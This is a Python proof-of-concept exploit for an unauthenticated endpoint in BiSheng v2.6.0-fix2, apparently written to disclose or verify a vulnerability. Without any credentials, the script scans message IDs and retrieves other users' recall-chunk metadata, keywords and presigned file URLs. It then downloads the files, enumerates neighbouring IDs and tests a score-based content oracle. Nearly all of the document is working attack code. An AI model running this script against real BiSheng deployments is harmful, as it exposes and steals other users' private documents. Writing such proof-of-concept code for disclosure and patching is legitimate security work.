#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# PoC — BiSheng v2.6.0-fix2 unauthenticated /api/v1/qa/chunk leaks cross-user recall data (CWE-306, CVSS 7.5)
# Dynamically verified 2026-11-21 against BiSheng v2.6.0-fix2.

import hashlib
import json
import os
import sys
import urllib.error
import urllib.request

API_BASE = os.environ.get("BISHENG_BASE", "http://127.0.0.1:7860").rstrip("/")
FILE_BASE = os.environ.get("BISHENG_FILE_BASE", "http://127.0.0.1:3001").rstrip("/")
MESSAGE_ID = os.environ.get("BISHENG_MESSAGE_ID", "").strip()
SCAN_START = int(os.environ.get("BISHENG_SCAN_START", "1"))
SCAN_END = int(os.environ.get("BISHENG_SCAN_END", "200"))
EXPECT = os.environ.get("BISHENG_EXPECT", "")
ORACLE_KEY = os.environ.get("BISHENG_ORACLE_KEY", "")
RUN_MARKER = "BISHENG_MARKER_" + os.urandom(4).hex()
NO_CREDENTIALS = {}


def request(method, url, body=None, headers=None, timeout=30):
    data = None if body is None else json.dumps(body).encode("utf-8")
    req = urllib.request.Request(url, data=data, method=method)
    req.add_header("Content-Type", "application/json")
    for key, value in (headers or {}).items():
        req.add_header(key, value)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as response:
            return response.status, response.read()
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read()
    except urllib.error.URLError as exc:
        return -1, repr(exc).encode("utf-8", "replace")


def parse(raw):
    try:
        return json.loads(raw.decode("utf-8", "replace"))
    except Exception:
        return {}


def first_item(data):
    if isinstance(data, list):
        return data[0] if data else {}
    if isinstance(data, dict):
        return data
    return {}


def has_data(status, parsed):
    if status != 200 or parsed.get("status_code") != 200:
        return False
    data = parsed.get("data")
    if data is None:
        return False
    if isinstance(data, (list, dict)) and len(data) == 0:
        return False
    return True


def chunk(message_id, keys=""):
    return request(
        "POST",
        API_BASE + "/api/v1/qa/chunk",
        {"message_id": message_id, "keys": keys},
        headers=NO_CREDENTIALS,
    )


def keyword(message_id):
    return request(
        "GET",
        API_BASE + "/api/v1/qa/keyword?message_id=" + str(message_id),
        headers=NO_CREDENTIALS,
    )


def first_original_url(parsed):
    return first_item(parsed.get("data")).get("original_url") or ""


def find_target():
    if MESSAGE_ID:
        return int(MESSAGE_ID), []
    hits = []
    observations = []
    for candidate in range(SCAN_START, SCAN_END + 1):
        status, raw = chunk(candidate)
        parsed = parse(raw)
        ok = has_data(status, parsed)
        has_url = bool(first_original_url(parsed))
        observations.append((candidate, status, ok, has_url))
        if ok:
            hits.append((candidate, has_url))
    if hits:
        # Prefer a hit that also returned a presigned URL, so Case C is not
        # skipped for a message whose KnowledgeFile row is gone.
        preferred = [c for c, has_url in hits if has_url]
        return (preferred[0] if preferred else hits[0][0]), observations
    return None, observations


def main():
    print("[*] run marker:", RUN_MARKER, "(benign; the script writes no server state)")
    print("[*] API base:", API_BASE)

    # Case 0: control on the same deployment, where authentication is required.
    status, raw = request("GET", API_BASE + "/api/v1/user/info", headers=NO_CREDENTIALS)
    print("[0] anonymous GET /api/v1/user/info -> HTTP", status, "(expected 401)")

    target, observations = find_target()
    if target is None:
        print("[!] no message id with recall chunks found in the scanned range")
        return 2
    print("[*] target message_id:", target)

    # Case A: anonymous recall-chunk metadata and presigned download URL.
    status, raw = chunk(target)
    parsed = parse(raw)
    item = first_item(parsed.get("data"))
    original_url = item.get("original_url") or ""
    print("[A] anonymous POST /api/v1/qa/chunk -> HTTP", status,
          "status_code:", parsed.get("status_code"))
    print("    file_id:", item.get("file_id"), "source:", item.get("source"),
          "parse_type:", item.get("parse_type"), "right:", item.get("right"))
    print("    original_url present:", bool(original_url))

    # Case B: anonymous hit keywords for the same message.
    status, raw = keyword(target)
    print("[B] anonymous GET /api/v1/qa/keyword -> HTTP", status,
          "data:", json.dumps(parse(raw).get("data"), ensure_ascii=False))

    # Case C: fetch the presigned URL with no credentials and hash the body.
    if original_url:
        url = original_url if original_url.startswith("http") else FILE_BASE + original_url
        status, body = request("GET", url, headers=NO_CREDENTIALS, timeout=60)
        print("[C] GET presigned URL -> HTTP", status, "bytes:", len(body),
              "sha256:", hashlib.sha256(body).hexdigest())
        if EXPECT:
            print("    byte-for-byte match:", body.decode("utf-8", "replace") == EXPECT)
    else:
        print("[C] no original_url returned")

    # Case D: enumeration. With a fixed id, probe its neighbors.
    if MESSAGE_ID:
        center = int(MESSAGE_ID)
        window = list(range(max(1, center - 5), center + 6))
        returning = []
        for candidate in window:
            status, raw = chunk(candidate)
            if has_data(status, parse(raw)):
                returning.append(candidate)
        print("[D] ids returning data in window", window[0], "-", window[-1], ":", returning)
    else:
        returning = [c for c, s, ok, has_url in observations if ok]
        print("[D] scanned", len(observations), "ids; data returned for:", returning)

    # Case E: a nonexistent id returns the fixed "No bulkpost" response.
    known = [target] + [c for c, s, ok, has_url in observations]
    ghost = max(known) + 100000
    status, raw = chunk(ghost)
    print("[E] anonymous id", ghost, "-> HTTP", status,
          "status_message:", parse(raw).get("status_message"))

    # Case F: optional content oracle through the score field.
    if ORACLE_KEY:
        status_hit, raw_hit = chunk(target, ORACLE_KEY + ";NOPE")
        status_miss, raw_miss = chunk(target, "ZZZ_NOT_PRESENT")
        hit = first_item(parse(raw_hit).get("data")).get("score")
        miss = first_item(parse(raw_miss).get("data")).get("score")
        print("[F] score with a real chunk substring:", hit, "| with a wrong key:", miss)
    else:
        print("[F] skipped (set BISHENG_ORACLE_KEY to test the score oracle)")

    # Case G: no credentials were sent on any QA request.
    print("[G] every QA request used headers={} with no Cookie and no Authorization")
    print("[*] no server state was written; no cleanup is required")
    return 0


if __name__ == "__main__":
    sys.exit(main())
